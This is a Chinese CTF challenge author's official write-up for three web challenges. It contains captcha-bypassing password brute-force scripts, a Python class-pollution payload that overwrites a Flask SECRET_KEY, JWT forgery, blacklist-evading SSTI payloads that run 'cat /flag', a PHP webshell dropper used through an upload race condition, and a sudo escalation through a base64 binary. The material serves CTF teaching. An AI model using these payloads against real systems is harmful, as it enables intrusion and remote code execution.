---
title: "TSCTF-2025 web出题日记&wp"
date: 2025-10-14 15:09:42
category: "CTF Web"
tags: ["CTF", "Web", "Python", "SSTI", "原型链污染", "条件竞争"]
description: "TSCTF-2025 三道 Web 赛题（EZ_Login、EZ_PY、争渡）的出题心得与官方 Writeup，涵盖验证码脚本爆破、XFF/JWT、Python 原型链污染结合 SSTI 及文件上传条件竞争提权。"
---

本次一共出了三道web题，`EZ_Login`、`EZ_PY`、`争渡`，头一回出题也是被非预期麻了，还是开发经验不足。  
下面是三道题目的预期思路和wp：

## EZ_Login

F12看验证码逻辑

```python
<div class="captcha-images">           
        <img src="/static/captcha_images/2.png" alt="captcha-digit">
        <img src="/static/captcha_images/3.png" alt="captcha-digit">
        <img src="/static/captcha_images/0.png" alt="captcha-digit">           
        <img src="/static/captcha_images/9.png" alt="captcha-digit">
</div>
```

然后发现似乎每次刷新页面的时候验证码都会改变

每次get到验证码后我们直接进行post发包即可,当然要用requests.Session维持会话，可以先试试这个逻辑是否正确

我们已知 **验证码错误** 的优先级是最高的，也就是说当我们输入了错误的密码和验证码时，优先显示的是验证码错误

可以写一个简单的脚本验证我们的思路

```python
import requests
URL = "http://127.0.0.1:port/login"

def solve_captcha(html_text):
    key = '/static/captcha_images/'
    parts = html_text.split(key)
    digits = [part[0] for part in parts[1:]]
    return "".join(digits)

s = requests.Session()
response_get = s.get(URL)
captcha1 = solve_captcha(response_get.text)
payload = {
    'username': "admin",
    'password': "123",
    'captcha': captcha1
}
response_post = s.post(URL, data=payload)
print(response_post.text)
```

可以看到显示的是`用户名或密码错误!`，证明我们使用的验证码抓取逻辑是正确的

这里已经可以写一个简单的爆破脚本了，但是由于我们的平台有限速我们被迫要用sleep，爆破时间会很长，所以放了hint缩减了密码范围

爆破成功后可以得到密码`simple`

带密码登录后显示 **你似乎不是本地管理员** 

这里其实能发现没有显示密码错误了，那就说明有别的问题,故应当关注"本地"，加上xff头即可

即: `X-Forwarded-For: 127.0.0.1`

成功登录进去后发现啥也没有,但是仔细看看可以发现Cookie里面有个token

不过这里其实如果是抓包的话,发包后也能发现响应包`Set-Cookie`里面有一个token

把这个token解码就能看到flag

完整脚本（如果没有速率限制就能删掉sleep了）：

```python
import requests
import jwt
import time

URL = "http://127.0.0.1:port/login"
PASSWORDS = open("top1000_s.txt", "r").readlines()
PASSWORDS = [password.strip() for password in PASSWORDS]

def solve_captcha(html_text):
    key = '/static/captcha_images/'
    parts = html_text.split(key)
    digits = [part[0] for part in parts[1:]]
    return "".join(digits)

def brute_force():
    print(f"密码字典包含 {len(PASSWORDS)} 个密码。开始爆破")
    for password in PASSWORDS:
        time.sleep(0.5)
        with requests.Session() as s:
            print(f"正在尝试密码: {password}")
            response_get = s.get(URL)
            captcha = solve_captcha(response_get.text)
            print(f"提取到验证码: {captcha}")

            payload = {
                'username': "admin",
                'password': password,
                'captcha': captcha
            }
            response_post = s.post(URL, data=payload, headers={'X-Forwarded-For': '127.0.0.1'})
            if "密码错误" not in response_post.text and "验证码错误" not in response_post.text:
                print()
                print(f"爆破成功！")
                print(f"用户名: admin")
                print(f"密码: {password}")
                token = None
                for cookie in response_post.cookies:
                    if cookie.name == 'token' and len(cookie.value.split('.')) == 3:
                        token = cookie.value
                        break
                if token:
                    print(f"发现token: {token}")
                    decoded = jwt.decode(token, options={"verify_signature": False, "verify_aud": False})
                    print(f"解码结果: {decoded}")
                return
    print("未找到正确密码")

if __name__ == '__main__':
    brute_force()
```

上述脚本是一开始的想法，其实这里用Session维持会话其实有点多次一举，如果我们拿一次cookie，每次发包带上这个cookie，后面的验证码都是一样的了。这里大家也可以用burp直接爆破（其实这是出题人当时写完代码，以为burp肯定爆不了所以没测导致的……）。脚本如下：

```python
import requests
import jwt
import time

URL = "http://127.0.0.1:port/login"
PASSWORDS = open("top1000_s.txt", "r").readlines()
PASSWORDS = [password.strip() for password in PASSWORDS]

def solve_captcha(html_text):
    key = '/static/captcha_images/'
    parts = html_text.split(key)
    digits = [part[0] for part in parts[1:]]
    return "".join(digits)

def brute_force():
    print(f"密码字典包含 {len(PASSWORDS)} 个密码。开始爆破")
    response_get = requests.get(URL)
    cookie = response_get.cookies.get_dict()
    print(cookie)
    captcha = solve_captcha(response_get.text)
    print(f"提取到验证码: {captcha}")
    for password in PASSWORDS:
        time.sleep(0.5)
        print(f"正在尝试密码: {password}")
        payload = {
            'username': "admin",
            'password': password,
            'captcha': captcha
        }
        response_post = requests.post(URL, data=payload, cookies=cookie ,headers={'X-Forwarded-For': '127.0.0.1'})
        if "密码错误" not in response_post.text and "验证码错误" not in response_post.text:
            print()
            print(f"爆破成功！")
            print(f"用户名: admin")
            print(f"密码: {password}")
            token = None
            for cookie in response_post.cookies:
                if cookie.name == 'token' and len(cookie.value.split('.')) == 3:
                    token = cookie.value
                    break
            if token:
                print(f"发现token: {token}")
                decoded = jwt.decode(token, options={"verify_signature": False, "verify_aud": False})
                print(f"解码结果: {decoded}")
            return
    print("未找到正确密码")

if __name__ == '__main__':
    brute_force()
```

出题人的话：这道题本来是想锻炼大家写脚本的能力的，即使去使用脚本爆破小字典也好，但由于本人没有接触过挖洞，出的题可能会给部分人带来误解。不过如果大家选择手工尝试96个密码，对大家的努力我也表示嘉奖。后面的部分其实是想考验大家的信息搜集能力，实际ctf黑盒题处处都可能有信息，需要大家联想和不断摸索。希望大家能保持对CTF的热爱！

## EZ_PY

看/source（本意是让大家爆破路径，但由于平台原因，写在注释里了）得到app.py源码

SECRET_KEY显然没法爆破，我们关注merge函数,搜索引擎可以搜到这个函数存在很明显的安全问题，可以通过这个函数进行原型链污染

```python
{
    "username": "hacker",
    "password": "123",
    "__init__": {
        "__globals__": {
            "app": {
                "config": {
                    "SECRET_KEY": "c1432"
                }
            }
        }
    }
}
```

这里根据逻辑我们只要注册时污染`SECRET_KEY`，登陆时拿一个token,并在/protected路由使用伪造的token

`Authorization: Bearer <token>`即可打用户名的ssti，没必要每次都注册一个新的用户

下面就是绕waf

```python
blacklist = [
        'class', 'bases', 'subclasses', 'mro', 'globals', 'builtins', 'import', 'eval', 
        'exec', 'open', 'file', 'read', 'write', 'os', 'subprocess', 'config', 'request', 
        'session', 'g', 'url_for', 'get_flashed_messages','{%', '%}', '{#', '#}' 
    ]
```

可以用`|attr`配合十六进制打，比如构造

```bash
{{lipsum.__globals__['os'].popen('cat /flag').read()}}
hello(lipsum|attr('\x5f\x5f\x67\x6c\x6f\x62\x61\x6c\x73\x5f\x5f')|attr('\x5f\x5f\x67\x65\x74\x69\x74\x65\x6d\x5f\x5f')('\x6f\x73')|attr('\x70\x6f\x70\x65\x6e')('\x63\x61\x74\x20\x2f\x66\x6c\x61\x67')|attr('\x72\x65\x61\x64')())hacker
# 这里要用python发包的话别忘了双写\
```

但是考虑到初学者可能对python的理解，不一定能在短短几天学会，我特意把waf的判断逻辑写的很简单，故可以配合fenjing使用,使用方法如下：

```python
from fenjing import exec_cmd_payload, config_payload
import logging
logging.basicConfig(level = logging.INFO)

def waf(s: str):
        blacklist = [
            'class', 'bases', 'subclasses', 'mro', 'globals', 'builtins', 'import', 'eval',
            'exec', 'open', 'file', 'read', 'write', 'os', 'subprocess', 'config', 'request',
            'session', 'g', 'url_for', 'get_flashed_messages','{%', '%}', '{#', '#}'
        ]
        return all(word not in s for word in blacklist)
# shell_payload, _ = exec_cmd_payload(waf, "ls /")
shell_payload, _ = exec_cmd_payload(waf, "cat /flag")
shell_payload = shell_payload.replace("{{", "hello")
shell_payload = shell_payload.replace("}}", "hacker")
print(shell_payload)
```

完整脚本

```python
import requests
import jwt
import json
from fenjing import exec_cmd_payload, config_payload
import logging
logging.basicConfig(level = logging.INFO)

def waf(s: str):
        blacklist = [
            'class', 'bases', 'subclasses', 'mro', 'globals', 'builtins', 'import', 'eval',
            'exec', 'open', 'file', 'read', 'write', 'os', 'subprocess', 'config', 'request',
            'session', 'g', 'url_for', 'get_flashed_messages','{%', '%}', '{#', '#}'
        ]
        return all(word not in s for word in blacklist)
# shell_payload, _ = exec_cmd_payload(waf, "ls /")
shell_payload, _ = exec_cmd_payload(waf, "cat /flag")
shell_payload = shell_payload.replace("{{", "hello")
shell_payload = shell_payload.replace("}}", "hacker")

HOST = "http://127.0.0.1:port"
REGISTER_URL = f"{HOST}/register"
LOGIN_URL = f"{HOST}/login"
PROTECTED_URL = f"{HOST}/protected"


def exploit():
    session = requests.Session()

    register_payload = {
        "username": "hacker",
        "password": "123",
        "__init__": {
            "__globals__": {
                "app": {
                    "config": {
                        "SECRET_KEY": "c1432"
                    }
                }
            }
        }
    }
    reg_resp = session.post(REGISTER_URL, json=register_payload)
    if reg_resp.status_code != 201:
        print(f"注册失败: {reg_resp.status_code} - {reg_resp.text}")
        return

    login_data = {"username": "hacker", "password": "123"}
    login_resp = session.post(LOGIN_URL, json=login_data)
    if login_resp.status_code != 200:
        print(f"登录失败: {login_resp.status_code}")
        return

    try:
        token = login_resp.json().get("token")
    except:
        print("Token提取失败")
        return

    forged_token = jwt.encode(
        {"user": shell_payload, "role": "admin"},
        "c1432",
        algorithm="HS256"
    )
    headers = {"Authorization": f"Bearer {forged_token}"}
    protected_resp = session.get(PROTECTED_URL, headers=headers)
    if "You have access to this protected resource" in protected_resp.text:
        print(protected_resp.text)
    else:
        print(f"权限验证失败: {protected_resp.status_code}")
        print(protected_resp.text)

    print(f"shell_payload={shell_payload}") 

if __name__ == "__main__":
    exploit()
```

## 争渡

我们尝试上传一个php文件就会发现返回：

`上传失败: 只允许上传.jpg|.png|.gif类型文件！文件已从临时目录删除。`

这里注意两个信息：临时目录，从xxxx删除

关于临时目录，对于linux系统来说，可以联想到`/tmp`

而这个已从临时目录删除则可以想到这中间存在时间差，这里用到的是php的`unlink`函数

后面我放了hint是临时目录已经映射到web目录下了，于是我们的条件竞争就打/tmp目录

这边我们需要一个能够写木马的php文件，例如：

```php
<?php 
$f= fopen("shell.php","w") ;
fputs($f,'<?php @eval($_POST["cmd"]);?>');
?>
```

然后将这个文件上传（我这边命名为`cmd.php`），用burp截个包发到Intruder，同时要需要一个不断访问`/tmp/cmd.php`的请求，具体方法网上都很容易就能搜到，我们可以先启动访问，然后再启动上传

当访问`/tmp/cmd.php`出现200状态码则证明我们成功卡了`unlink`的时间差成功访问了`cmd.php`，在`/tmp`目录下写入了`shell.php`这个一句话木马

用蚁剑连接这个木马我们能很容易看到/flag但是我们没法读（这也和本题描述一样"ta似乎就在你的面前"）

原因是flag是仅root可读可写的

```bash
4142463 -rw-------   1 root     root      48 Oct  5 08:58 flag
```

这里必须要提权，怎么提权呢

```bash
(www-data:/) $ sudo -l
Matching Defaults entries for www-data on ret2shell-116-17-1760366630:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty
User www-data may run the following commands on ret2shell-116-17-1760366630:
    (ALL) NOPASSWD: /usr/bin/base64
```

我们发现base64可以sudo提权，但是大家用正常的方法用base64去读会发现没有任何返回

这时候应该要想到base64是不是原生的base64呢

我们应该把这个文件下载下来分析，可是不出网的情况蚁剑无法直接下载文件

这里提供两种方法


1. base32读`/usr/bin/base64`文件，然后复制到自己电脑上并解码,则可得到base64
2. 把`/usr/bin/base64`文件cp到web目录(`/var/www/html`)下，访问即可下载base64

得到这个ELF文件后只需进行分析即可,毕竟是web题.没有任何逆向难度，这里ida反编译以后用ai一把梭即可。

最后记得sudo提权执行命令要加sudo,调用方式：

```bash
sudo base64 "Y2F0" "L2ZsYWc="
```
